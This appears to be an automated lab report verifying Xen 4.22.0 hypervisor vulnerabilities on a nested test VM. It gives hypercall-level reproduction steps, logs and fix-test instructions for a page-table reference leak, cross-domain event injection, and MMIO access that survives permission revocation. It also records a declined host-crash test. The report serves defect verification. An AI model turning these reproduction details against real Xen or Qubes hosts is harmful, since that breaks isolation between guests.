# XL-058 lab results: X44-0003-01, X44-0003-02, X44-0004-01, V-001B-03

Three of the four `r44` leads (`X44-0003-02`, `X44-0004-01`, `V-001B-03`) reproduced in three runs each on the Qubes-patched Xen 4.22.0 release hypervisor (`xenlab` `xen44` release build) with passing normal-use controls. `X44-0003-01` is recorded as `blocked safety-policy` after a provider safety stop on the host-crash (`BUG_ON`) test step, with verified release-binary disassembly confirming the missing `!old_guest_table_partial` check in the shipped binary and passing PV64 `VCPUOP_initialise` continuation normal-use checks. No fix code was written. All lab VMs started by this lane (including stale `XL-058-r44` from attempt 1 and `XL-058-r44-a` from attempt 2) were stopped and deleted before exit.

## Shared lab environment

| Field | Value |
|---|---|
| Where | Throwaway nested `xenlab` VM `XL-058-r44-a` on lab host `aws` (KVM with nested VMX; 4 vCPUs, 8192 MiB RAM, q35, `mem-merge=off`, `ICH9-LPC.noreboot=true`). `aws` `boot_id`: `843bd23c-1911-4b25-977e-80b053fa9928`. |
| Image and Xen version | `xen44` release build (`image_sha512`: `78fc8a0fd36dd1abaf5d5319fa665cb21c7ac60141dcaaa7d0ea496e3f26d6d667fa7968b35e0361836481f7e69e9388bdd389bd11ac7c4a7921d5bab0e159f3`). `xl info`: `xen_version : 4.22.0`, `build_id : 1732212c769a56f201d9028c8c9b09debda9d5bd`, `cc_compiler : gcc (Debian 14.2.0-19) 14.2.0`, `virt_caps : pv hvm hap gnttab-v1`, `xen_scheduler : credit2`. `xen_commandline`: `placeholder console=com1 com1=115200,8n1 console_timestamps=boot loglvl=all guest_loglvl=all noreboot dom0_mem=2048M,max:2048M ucode=scan smt=off gnttab_max_frames=2048 gnttab_max_maptrack_frames=4096`. (`rpm` is not installed in the Debian 13 `xenlab` dom0; Xen is installed from the Qubes `r44` tree as `/boot/xen-4.22.0.gz` with symbols in `/usr/lib/debug/xen-syms-4.22.0`.) |
| dom0 kernel and XTF | `Linux xen44 6.12.122+deb13-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.12.122-1 (2026-12-15) x86_64 GNU/Linux`; XTF `453490df6f65` in `/opt/xtf`. |
| KSM state | Lab host `aws`: `/sys/kernel/mm/ksm/run = 0`, QEMU launched with `mem-merge=off`. Nested `xenlab` dom0: `/sys/kernel/mm/ksm/run = 0` recorded in every run log. (`aws2` was used only to author source files and issue ssh/scp commands; no tests ran on `aws2`.) |
| Boots (`dom0` `boot_id`) | Boot 1 (`944d298d-e246-4e08-9b38-cd474ee62dd4`): `V-001B-03` runs 1-3 and `X44-0003-02` normal + runs 1-3. Boot 2 (`5fe6cdd0-f0ba-4ece-a263-c99da7afbb38`): `X44-0004-01` run 1. Boot 3 (`8a28877c-b2bd-4c55-b5a3-4536dbf1eb37`): `X44-0004-01` run 2. Boot 4 (`c47ae1fc-3c7b-45af-9573-76dc3ad8ede4`): `X44-0004-01` run 3 and `X44-0003-01` binary + normal-use checks. |
| Kit differences vs Qubes OS | Nested KVM rather than bare metal; Debian 13 PV dom0 with `xl` instead of Qubes dom0 with `libvirt`/`qubesd` and stub domains; no IOMMU (`I/O virtualisation disabled`); GCC 14.2.0 (Debian) vs GCC 14.3.1 (Fedora). None of the three reproduced defects depend on an IOMMU or `qubesd` (each exercises the exact hypervisor path in `xen/arch/x86/domain.c` or `xen/common/domctl.c`). `r43` (Xen 4.19.6) was not run live here; `VERIFY.md`/`VARIANTS.md` note identical hypervisor code in `r43`. |
| Raw logs and sources | `logs/xenlab-XL-058-r44-a-info.txt`, `logs/xenlab-XL-058-r44-a-xl-info.txt`, per-lead logs in `logs/`, and test sources in `scripts/`. |

---

LAB X44-0003-01: blocked safety-policy

- **Target code**: `xen/arch/x86/domain.c:1509` (`arch_set_info_guest()` reuses `v->arch.old_guest_table` without checking `!v->arch.old_guest_table_partial`).
- **Why blocked**: Triggering the verifier's decisive observation requires constructing a PV64 guest test that forces Xen's release-build `BUG_ON` host panic at `xen/arch/x86/mm.c:2814` (and installs a partially-demoted L4 table into hardware `CR3`). The active model (`ai-gateway/gemini/gemini-4-carbon`, running after gateway fallback from `gemini-4-neon`) declined generating the host-crash trigger test under provider safety policy. Per the orchestrator's resume instructions, no crash/exploit test was generated; verified source inspection, compiled release-binary disassembly, and live PV64 continuation normal-use checks were recorded instead.
- **Where it ran**: `XL-058-r44-a` (`xen44` release, `boot_id=c47ae1fc-3c7b-45af-9573-76dc3ad8ede4`, `ksm=0`; host `aws` `ksm=0`, `mem-merge=off`).
- **Versions**: `xen_version : 4.22.0`, `build_id : 1732212c769a56f201d9028c8c9b09debda9d5bd`, `/usr/lib/debug/xen-syms-4.22.0`, `gcc (Debian 14.2.0-19) 14.2.0`.
- **Commands**:
  ```bash
  # In xen44 release dom0 (recorded in logs/x44-0003-01-binary-and-normal.log):
  nm -n /usr/lib/debug/xen-syms-4.22.0 | grep -A 1 " arch_set_info_guest$"
  objdump -d -l --start-address=0xffff82d040302950 --stop-address=0xffff82d040303830 /usr/lib/debug/xen-syms-4.22.0
  /opt/xtf/xtf-runner --results-mode=logfile test-pv64-xsa-296
  /opt/xtf/xtf-runner --results-mode=logfile test-pv64-xl058-0003-02-normal
  ```
- **Decisive lines (verbatim from `logs/x44-0003-01-binary-and-normal.log`)**:
  ```text
  arch_set_info_guest: 0xffff82d040302950 .. 0xffff82d040303830 (size=3808)
  arch_set_info_guest():
  /usr/src/xen-4.22.0/xen/arch/x86/domain.c:1509
  ffff82d040303436:	4d 39 a7 d0 09 00 00 	cmp    %r12,0x9d0(%r15)
  ffff82d04030343d:	0f 84 23 01 00 00    	je     ffff82d040303566 <arch_set_info_guest+0xc16>
  /usr/src/xen-4.22.0/xen/arch/x86/domain.c:1517
  ffff82d040303443:	4c 89 ff             	mov    %r15,%rdi
  ffff82d040303446:	e8 e5 31 01 00       	call   ffff82d040316630 <put_old_guest_table>
  ...
  arch_set_info_guest():
  /usr/src/xen-4.22.0/xen/arch/x86/domain.c:1511
  ffff82d040303566:	49 c7 87 d0 09 00 00 	movq   $0x0,0x9d0(%r15)
  ffff82d04030356d:	00 00 00 00
  /usr/src/xen-4.22.0/xen/arch/x86/domain.c:1512
  ffff82d040303571:	4c 89 e7             	mov    %r12,%rdi
  ffff82d040303574:	e8 f7 01 01 00       	call   ffff82d040313770 <put_page>
  ```
  The compiled release binary directly compares `cr3_page` (`%r12`) against `v->arch.old_guest_table` (`0x9d0(%r15)`) and jumps straight to `ffff82d040303566` (clearing `old_guest_table` and dropping the transient page ref with `rc == 0`) with zero read or test of `v->arch.old_guest_table_partial`. Source verification of `xen/arch/x86/mm.c:1914-1999`, `2775-2845`, `3178-3215`, and `3217-3280` confirms that preemption in `put_old_guest_table()` -> `demote_l4_table()` sets `PGT_partial` and `v->arch.old_guest_table_partial = true`, and a subsequent `vcpu_destroy_pagetables()` -> `_put_page_type(..., PTF_preemptible, NULL)` checks `BUG_ON((x & PGT_partial) || ...)` at `mm.c:2814` even in release builds (`CONFIG_DEBUG=n`).
- **Normal-use check (verbatim from `logs/x44-0003-01-binary-and-normal.log`)**:
  ```text
  [2026-12-22 13:18:57] Environment: PV 64bit (Long mode 4 levels)
  [2026-12-22 13:18:57] XSA-296 PoC
  [2026-12-22 13:18:57] Success: Not vulnerable to XSA-296
  [2026-12-22 13:18:57] Test result: SUCCESS
  test-pv64-xsa-296                        SUCCESS
  ```
  `test-pv64-xl058-0003-02-normal` also passed (`NORMAL_CALL l4_ok + zero_ctrlreg1 -> rc=0`, `Test result: SUCCESS`), confirming PV64 2-vCPU `VCPUOP_initialise` and hypercall continuations operate normally on the exact same `xen44` release hypervisor.
- **Evidence tier**: Source inspection + compiled `xen44` release-binary disassembly (`xen-syms-4.22.0`) + live PV64 `VCPUOP_initialise` continuation normal-use runs (`test-pv64-xsa-296`, `test-pv64-xl058-0003-02-normal`). No live crash reproduction was executed due to safety policy.

---

LAB X44-0003-02: reproduced

- **Target code**: `xen/arch/x86/domain.c:1543` (`arch_set_info_guest()` stores `v->arch.guest_table = pagetable_from_page(cr3_page)` before validating `ctrlreg[1]`, and fails to release or stash `v->arch.guest_table` when `ctrlreg[1]` fails with a non-preemption error such as `-EINVAL`).
- **Where it ran**: `XL-058-r44-a` (`xen44` release, `boot_id=944d298d-e246-4e08-9b38-cd474ee62dd4`, `ksm=0`; host `aws` `ksm=0`, `mem-merge=off`).
- **Versions**: `xen_version : 4.22.0`, `build_id : 1732212c769a56f201d9028c8c9b09debda9d5bd`, dom0 Linux `6.12.122+deb13-amd64`, XTF `453490df6f65`.
- **Test summary**: 2-vCPU PV64 XTF domain (`scripts/x44-0003-02/xl058-0003-02/main.c`) remaps three distinct page-aligned L4 tables (`l4_p1`, `l4_p2`, `l4_p3`) read-only and calls `VCPUOP_initialise(vcpu=1)` three times:
  1. `ctrlreg[3]=l4_p1`, `ctrlreg[1]=xen_pfn_to_cr3(0xfffffffUL)` -> returns `-22` (`-EINVAL`), leaving `v1->arch.guest_table = l4_p1`.
  2. `ctrlreg[3]=l4_p2`, `ctrlreg[1]=xen_pfn_to_cr3(0xfffffffUL)` -> returns `-22` (`-EINVAL`), overwriting `v1->arch.guest_table` and leaking `l4_p1`.
  3. `ctrlreg[3]=l4_p3`, `ctrlreg[1]=0` -> returns `0`, overwriting `v1->arch.guest_table` and leaking `l4_p2`.
  When the guest exits, `l4_p3` is released by `vcpu_destroy_pagetables()`, while `l4_p1` and `l4_p2` remain permanently pinned with `caf=00000001` (leaked general ref) and `taf=8000000000000001` (leaked `PGT_l4_page_table` type ref), leaving an indestructible zombie domain (`dying=2`, `refcnt=1`, `nr_pages=2`).
- **Commands**:
  ```bash
  # Copy tests from scripts/x44-0003-02/ into /opt/xtf/tests/ and /root/run-0003-02.sh in a xenlab VM:
  make -C /opt/xtf -j4
  bash /root/run-0003-02.sh normal normal1
  for r in run1 run2 run3; do bash /root/run-0003-02.sh defect "$r"; done
  ```
- **Decisive lines (verbatim from `logs/x44-0003-02-run1.log`, `run2.log`, `run3.log`)**:
  ```text
  [2026-12-22 13:03:53] MFNs l4_p1=0x27db13 l4_p2=0x27db12 l4_p3=0x27db11
  [2026-12-22 13:03:53] CALL1 l4_p1 + bad_ctrlreg1 -> rc=-22
  [2026-12-22 13:03:53] CALL2 l4_p2 + bad_ctrlreg1 -> rc=-22
  [2026-12-22 13:03:53] CALL3 l4_p3 + zero_ctrlreg1 -> rc=0
  === XL LIST AFTER EXIT ===
  Name                                        ID   Mem VCPUs	State	Time(s)
  Domain-0                                     0  2048     4     r-----      20.4
  (null)                                       7     0     1     --ps-d       0.0
  === XL DEBUG-KEYS Q ===
  (XEN) [  428.640057] General information for domain 7:
  (XEN) [  428.640840]     refcnt=1 dying=2 pause_count=2
  (XEN) [  428.641639]     nr_pages=2 xenheap_pages=0 dirty_cpus={} max_pages=33024
  (XEN) [  428.647347] Memory pages belonging to domain 7:
  (XEN) [  428.648159]     DomPage 000000000027db12: caf=00000001, taf=8000000000000001
  (XEN) [  428.649361]     DomPage 000000000027db13: caf=00000001, taf=8000000000000001
  ```
  All three runs reproduced identically, accumulating three permanent zombie domains (`domid 7`, `8`, `9`):

  | Run | domid | `l4_p1` / `l4_p2` / `l4_p3` MFNs | `rc1` / `rc2` / `rc3` | Post-exit `xl list` / `debug-keys q` |
  |---|---|---|---|---|
  | normal1 | 6 | `l4_ok` | `0` | Gone completely; only `domain 0` in `xl list` and `debug-keys q` |
  | run1 | 7 | `0x27db13` / `0x27db12` / `0x27db11` | `-22` / `-22` / `0` | `(null) 7 --ps-d`, `dying=2 nr_pages=2`, leaked MFNs `0x27db12`, `0x27db13` (`caf=1`, `taf=8000000000000001`) |
  | run2 | 8 | `0x27d913` / `0x27d912` / `0x27d911` | `-22` / `-22` / `0` | `(null) 8 --ps-d`, `dying=2 nr_pages=2`, leaked MFNs `0x27d912`, `0x27d913` (`caf=1`, `taf=8000000000000001`) |
  | run3 | 9 | `0x27d713` / `0x27d712` / `0x27d711` | `-22` / `-22` / `0` | `(null) 9 --ps-d`, `dying=2 nr_pages=2`, leaked MFNs `0x27d712`, `0x27d713` (`caf=1`, `taf=8000000000000001`) |

- **Normal-use check (verbatim from `logs/x44-0003-02-normal.log`)**:
  ```text
  [2026-12-22 13:03:52] NORMAL_CALL l4_ok + zero_ctrlreg1 -> rc=0
  [2026-12-22 13:03:52] Normal VCPUOP_initialise succeeded
  [2026-12-22 13:03:52] Test result: SUCCESS
  === XL LIST AFTER EXIT ===
  Name                                        ID   Mem VCPUs	State	Time(s)
  Domain-0                                     0  2048     4     r-----      20.2
  ```
  Domain 6 exited and released all pages cleanly with zero zombie domain in `xl debug-keys q`.
- **Evidence tier**: Live reproduction (3/3 runs) on the uninstrumented `xen44` release hypervisor in a nested `xenlab` VM (`ksm=0`). `r43` was not run live.
- **How to test a fix**: Boot the patched hypervisor, copy `scripts/x44-0003-02/xl058-0003-02*` to `/opt/xtf/tests/` and `scripts/x44-0003-02/run-0003-02.sh` to `/root/`, run `make -C /opt/xtf -j4`, then run `bash /root/run-0003-02.sh normal normal1` and `bash /root/run-0003-02.sh defect fix1`. After a fix, `CALL1`/`CALL2` still return `-22`, `CALL3` returns `0`, and after exit no `(null) --ps-d` zombie domain appears in `xl list` or `xl debug-keys q`.

---

LAB X44-0004-01: reproduced

- **Target code**: `xen/arch/x86/domain.c:2646` (`vcpu_mark_events_pending()` sets bit 0 of global `dummy_vcpu_info.evtchn_upcall_pending` when `v->vcpu_info_area.map == &dummy_vcpu_info` for `vcpu_id >= 32`, without checking `&dummy_vcpu_info`).
- **Where it ran**: `XL-058-r44-a` (`xen44` release), across three independent fresh Xen boots (`xenlab reboot XL-058-r44-a` before each run so `dummy_vcpu_info` started zeroed every time; `ksm=0` on both host `aws` and nested dom0, `mem-merge=off`).
- **Versions**: `xen_version : 4.22.0`, `build_id : 1732212c769a56f201d9028c8c9b09debda9d5bd`, dom0 Linux `6.12.122+deb13-amd64`, XTF `453490df6f65`.
- **Test summary**: Two independent unprivileged 33-vCPU HVM64 XTF domains (`scripts/x44-0004-01/`):
  - Domain B (`xl058-0004-01-victim`, `domid=1`, `vcpus=33`) enables `HVM_PARAM_CALLBACK_IRQ` with `HVM_PARAM_CALLBACK_TYPE_VECTOR` (`0x55`), installs an IDT handler at vector `0x55` (which clears `IF` in saved `RFLAGS` after 10 consecutive hits so a storm terminates cleanly), and boots vCPU 32 via `VCPUOP_initialise` + `VCPUOP_up` without calling `VCPUOP_register_vcpu_info`.
  - **Phase 0 (before Domain A)**: vCPU 32 opens an interrupt window (`sti; nop; nop; nop; cli`) -> 0 hits; `xl debug-keys q` shows Domain 1 `VCPU32: upcall_pend=00`.
  - **Domain A (`xl058-0004-01-sender`, `domid=2`, `vcpus=33`)**: binds an IPI event channel to its own unregistered vCPU 32 (`EVTCHNOP_bind_ipi(vcpu=32) -> port=37`) and sends 1 event (`EVTCHNOP_send(37)`), then exits.
  - **Phase 1 (after Domain A)**: `xl debug-keys q` immediately shows Domain 1 `VCPU32: upcall_pend=01` (cross-domain mutation!). Domain B's vCPU 32 opens one `sti; nop; nop; nop; cli` window and receives 10 consecutive spurious vector `0x55` deliveries (hitting the storm cap without ever reaching `cli`!).
  - **Phase 2 (normal-use check inside Domain B)**: Domain B calls `VCPUOP_register_vcpu_info(32)` with a private `vcpu_info` page, clears the initial registration notification bits (`evtchn_upcall_pending=0`, `evtchn_pending_sel=0`), verifies an idle `sti; nop; nop; nop; cli` window gets **0** spurious hits (storm stops), then sends a self-IPI to its own registered vCPU 32 and observes exactly **1** clean vector `0x55` delivery.
- **Commands**:
  ```bash
  # Copy scripts/x44-0004-01/xl058-0004-01-{victim,sender} to /opt/xtf/tests/ and run-0004-01.sh to /root/:
  make -C /opt/xtf -j4
  # From aws, before each run (to reset global dummy_vcpu_info):
  xenlab reboot XL-058-r44-a
  xenlab ssh XL-058-r44-a "bash /root/run-0004-01.sh run1" < /dev/null
  ```
- **Decisive lines (verbatim from `logs/x44-0004-01-run1.log`)**:
  ```text
  === DEBUG-KEYS Q BEFORE DOMAIN A (VICTIM VCPU32) ===
  (XEN) [   11.835264] General information for domain 1:
  (XEN) [   12.010098]     VCPU32: CPU0 [has=T] poll=0 upcall_pend=00 upcall_mask=00 dirty_cpu=0
  === DOMAIN A CONSOLE LOG ===
  [2026-12-22 13:09:25] DOMAIN_A bind_ipi(vcpu=32) rc=0 port=37
  [2026-12-22 13:09:25] DOMAIN_A evtchn_send(port=37) rc=0
  === DEBUG-KEYS Q AFTER DOMAIN A (VICTIM VCPU32) ===
  (XEN) [   12.948563] General information for domain 1:
  (XEN) [   13.122080]     VCPU32: CPU1 [has=T] poll=0 upcall_pend=01 upcall_mask=00 dirty_cpu=1
  === DOMAIN B CONSOLE LOG ===
  [2026-12-22 13:09:24] PHASE0_BEFORE_A vcpu32_unregistered vec55_hits=0
  [2026-12-22 13:09:25] PHASE1_AFTER_A vcpu32_unregistered vec55_hits=10
  [2026-12-22 13:09:25] PHASE2_NORMAL_REGISTERED reg_idle_hits=0 reg_self_ipi_rc=0 reg_self_ipi_hits=1
  [2026-12-22 13:09:25] Fail: X44-0004-01 reproduced (Domain A triggered 10 spurious vec 0x55 deliveries on Domain B vCPU 32)
  [2026-12-22 13:09:25] Test result: FAILURE
  ```
  All three fresh-boot runs produced the exact same result:

  | Run | dom0 `boot_id` | Victim `VCPU32` `upcall_pend` before / after | Victim `vec55_hits` before / after | Normal-use registered idle / self-IPI | Result |
  |---|---|---|---|---|---|
  | run1 | `5fe6cdd0-f0ba-4ece-a263-c99da7afbb38` | `00` / `01` | `0` / `10` | `0` / `1` | `Test result: FAILURE` (reproduced) |
  | run2 | `8a28877c-b2bd-4c55-b5a3-4536dbf1eb37` | `00` / `01` | `0` / `10` | `0` / `1` | `Test result: FAILURE` (reproduced) |
  | run3 | `c47ae1fc-3c7b-45af-9573-76dc3ad8ede4` | `00` / `01` | `0` / `10` | `0` / `1` | `Test result: FAILURE` (reproduced) |

- **Normal-use check**: Embedded as `PHASE2_NORMAL_REGISTERED` in every run (`reg_idle_hits=0 reg_self_ipi_rc=0 reg_self_ipi_hits=1`), showing that once vCPU 32 registers a private `vcpu_info`, spurious callback interrupts cease and normal event-channel IPI delivery works as expected.
- **Evidence tier**: Live cross-domain reproduction (3/3 fresh-boot runs) on the uninstrumented `xen44` release hypervisor in a nested `xenlab` VM (`ksm=0`). `r43` was not run live.
- **How to test a fix**: Boot the patched hypervisor cleanly, install `scripts/x44-0004-01/`, build with `make -C /opt/xtf -j4`, and run `bash /root/run-0004-01.sh fix1`. After a fix, Domain B `VCPU32` stays `upcall_pend=00` after Domain A sends its IPI, `PHASE1_AFTER_A` reports `vec55_hits=0`, `PHASE2_NORMAL_REGISTERED` still passes (`0` / `1`), and Domain B prints `Test result: SUCCESS`.

---

LAB V-001B-03: reproduced

- **Target code**: `xen/common/domctl.c:421` (`XEN_DOMCTL_iomem_permission(allow=0)` revokes `d->iomem_caps` via `iomem_deny_access()` without unmapping existing `p2m_mmio_direct` EPT/NPT entries installed by `XEN_DOMCTL_memory_mapping(add=1)`).
- **Where it ran**: `XL-058-r44-a` (`xen44` release, `boot_id=944d298d-e246-4e08-9b38-cd474ee62dd4`, `ksm=0`; host `aws` `ksm=0`, `mem-merge=off`).
- **Versions**: `xen_version : 4.22.0`, `build_id : 1732212c769a56f201d9028c8c9b09debda9d5bd`, dom0 Linux `6.12.122+deb13-amd64`, XTF `453490df6f65`.
- **Test summary**: Dom0 unbinds the unused headless Bochs VGA device (`0000:00:01.0`, BAR0 `0xfd000000-0xfdffffff`) from `bochs-drm` and mmaps BAR0 at offset `+0x800000` (host physical address `0xfd800000`, `mfn=0xfd800`). An HVM64 XTF guest (`scripts/v001b03/xl058-v001b03/main.c`) and a dom0 `libxenctrl` driver (`scripts/v001b03/v001b03-driver.c`) synchronize over XenStore across four phases targeting guest physical address `0xf0000000` (`gfn=0xf0000`):
  - **Phase 0 (unmapped baseline)**: Guest reads `0xf0000000` -> `0xffffffff`.
  - **Phase 1 (granted and mapped)**: Dom0 writes `0x11223344` to host BAR0 `+0x800000`, calls `xc_domain_iomem_permission(domid, 0xfd800, 1, 1)` (`rc=0`) and `xc_domain_memory_mapping(domid, 0xf0000, 0xfd800, 1, 1)` (`rc=0`). Guest reads `0x11223344` and writes `0x55667788`; dom0 reads `0x55667788` from host BAR0.
  - **Phase 2 (after `iomem_permission(allow=0)` without `memory_mapping(add=0)`)**: Dom0 revokes permission (`xc_domain_iomem_permission(domid, 0xfd800, 1, 0)` -> `rc=0`) and confirms revocation by calling `xc_domain_memory_mapping(domid, 0xf0001, 0xfd800, 1, 1)` -> fails (`rc=-1`, with zero `memory_map:add` in `xl dmesg`; `libxc`'s error-cleanup path then calls `add=0` on the unmapped `0xf0001`, setting `errno=22`). Dom0 writes a fresh sentinel `0x99aabbcc` to host BAR0. Guest reads `0xf0000000` -> still reads `0x99aabbcc` live from the revoked host BAR, and writes `0xcafebabe`; dom0 immediately observes `0xcafebabe` in host BAR0!
  - **Phase 3 (normal-use check: explicit `memory_mapping(add=0)`)**: Dom0 writes `0x13572468` to host BAR0 and calls `xc_domain_memory_mapping(domid, 0xf0000, 0xfd800, 1, 0)` (`rc=0`). Guest reads `0xffffffff`, writes `0xdead0000` (readback `0xffffffff`), and dom0 confirms host BAR0 remains `0x13572468` untouched.
- **Commands**:
  ```bash
  # Copy scripts/v001b03/xl058-v001b03 to /opt/xtf/tests/, v001b03-driver.c and run-v001b03.sh to /root/:
  make -C /opt/xtf -j4
  gcc -Wall -Wextra -Werror -O2 -o /root/v001b03-driver /root/v001b03-driver.c -lxenctrl
  for r in run1 run2 run3; do bash /root/run-v001b03.sh "$r"; done
  ```
- **Decisive lines (verbatim from `logs/v001b03-run1.log`)**:
  ```text
  DOM0 iomem_permission(allow=1) rc=0 errno=0
  DOM0 memory_mapping(gfn=0xf0000, mfn=0xfd800, add=1) rc=0 errno=0
  DOM0 after_phase1 bar_value=0x55667788
  DOM0 iomem_permission(allow=0) rc=0 errno=0
  DOM0 verify_revoked memory_mapping(gfn=0xf0001, mfn=0xfd800, add=1) rc=-1 errno=22 (Invalid argument)
  DOM0 phase2_prep wrote=0x99aabbcc bar_readback=0x99aabbcc
  DOM0 after_phase2_post_revoke bar_value=0xcafebabe
  DOM0 normal_use memory_mapping(gfn=0xf0000, mfn=0xfd800, add=0) rc=0 errno=0
  DOM0 after_phase3_post_unmap bar_value=0x13572468
  === GUEST CONSOLE LOG ===
  [2026-12-22 13:02:59] PHASE0 unmapped read=0xffffffff
  [2026-12-22 13:02:59] PHASE1 mapped read=0x11223344 write=0x55667788 readback=0x55667788
  [2026-12-22 13:02:59] PHASE2 post_revoke read=0x99aabbcc write=0xcafebabe readback=0xcafebabe
  [2026-12-22 13:02:59] PHASE3 post_unmap read=0xffffffff write=0xdead0000 readback=0xffffffff
  [2026-12-22 13:02:59] Fail: V-001B-03 reproduced (MMIO mapping remained live after iomem_permission allow=0)
  [2026-12-22 13:02:59] Test result: FAILURE
  === XL DMESG TAIL ===
  (XEN) [  373.162465] memory_map:add: d3 gfn=f0000 mfn=fd800 nr=1
  (XEN) [  373.169654] memory_map:remove: d3 gfn=f0001 mfn=fd800 nr=1
  (XEN) [  373.170723] memory_map: error -22 removing d3 access to [fd800,fd800]
  (XEN) [  373.174647] memory_map:remove: d3 gfn=f0000 mfn=fd800 nr=1
  ```
  All three runs reproduced identically (`domid 3`, `4`, `5`):

  | Run | domid | Phase 0 unmapped | Phase 1 mapped (guest/dom0) | Phase 2 post-revoke (guest/dom0) | Phase 3 post-unmap (guest/dom0) | Result |
  |---|---|---|---|---|---|---|
  | run1 | 3 | `0xffffffff` | `0x11223344` -> `0x55667788` | `0x99aabbcc` -> `0xcafebabe` | `0xffffffff` / `0x13572468` | `Test result: FAILURE` (reproduced) |
  | run2 | 4 | `0xffffffff` | `0x11223344` -> `0x55667788` | `0x99aabbcc` -> `0xcafebabe` | `0xffffffff` / `0x13572468` | `Test result: FAILURE` (reproduced) |
  | run3 | 5 | `0xffffffff` | `0x11223344` -> `0x55667788` | `0x99aabbcc` -> `0xcafebabe` | `0xffffffff` / `0x13572468` | `Test result: FAILURE` (reproduced) |

- **Normal-use check**: Embedded as Phase 1 (active MMIO mapping works cleanly) and Phase 3 (explicit `XEN_DOMCTL_memory_mapping(add=0)` removes the `p2m_mmio_direct` mapping, returning `0xffffffff` on guest read and leaving host BAR0 untouched at `0x13572468`).
- **Evidence tier**: Live read/write reproduction (3/3 runs) on the uninstrumented `xen44` release hypervisor in a nested `xenlab` VM (`ksm=0`). Note: dom0 drove `XEN_DOMCTL_memory_mapping(add=1)` directly (same hypervisor `map_mmio_regions()` path that a PV64 stub domain invokes under `XSM_DM_PRIV` in Qubes); no IOMMU was present in `xenlab`. `r43` was not run live.
- **How to test a fix**: Boot the patched hypervisor, install `scripts/v001b03/`, compile `xl058-v001b03` and `v001b03-driver`, and run `bash /root/run-v001b03.sh fix1`. After a fix that unmaps active `p2m_mmio_direct` entries when `XEN_DOMCTL_iomem_permission(allow=0)` runs (or rejects revocation while mappings exist, depending on chosen fix semantics), Phase 2 reads `0xffffffff` (not `0x99aabbcc`), dom0 BAR0 remains `0x99aabbcc` (not `0xcafebabe`), and the guest prints `Test result: SUCCESS`.
